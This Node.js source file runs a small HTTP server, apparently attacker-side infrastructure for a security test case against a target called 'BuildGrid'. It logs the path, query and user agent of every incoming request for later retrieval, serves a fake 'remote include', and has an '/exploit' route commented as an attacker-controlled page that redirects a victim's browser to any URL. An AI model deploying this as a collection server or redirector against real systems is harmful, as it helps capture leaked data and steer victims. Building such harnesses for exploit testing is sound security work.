import http from 'node:http';

const PORT = 8030;
const logs = [];

const server = http.createServer((req, res) => {
  const url = new URL(req.url, 'http://localhost');

  if (url.pathname === '/log') {
    res.setHeader('content-type', 'application/json');
    res.end(JSON.stringify(logs, null, 2));
    return;
  }

  if (url.pathname === '/clear') {
    logs.length = 0;
    res.end('cleared');
    return;
  }

  // Attacker-controlled page: redirects the victim browser to any URL.
  if (url.pathname === '/exploit') {
    const target = url.searchParams.get('url');
    if (!target) {
      res.statusCode = 400;
      res.end('missing url');
      return;
    }
    res.writeHead(302, { location: target });
    res.end();
    return;
  }

  logs.push({
    at: new Date().toISOString(),
    path: decodeURIComponent(url.pathname),
    query: decodeURIComponent(url.search),
    raw: req.url,
    userAgent: req.headers['user-agent'] || null,
  });

  res.setHeader('content-type', 'text/plain');
  res.end('# remote include fetched by BuildGrid\n');
});

server.listen(PORT, '0.0.0.0', () => console.log(`[case01-bin] listening on :${PORT}`));
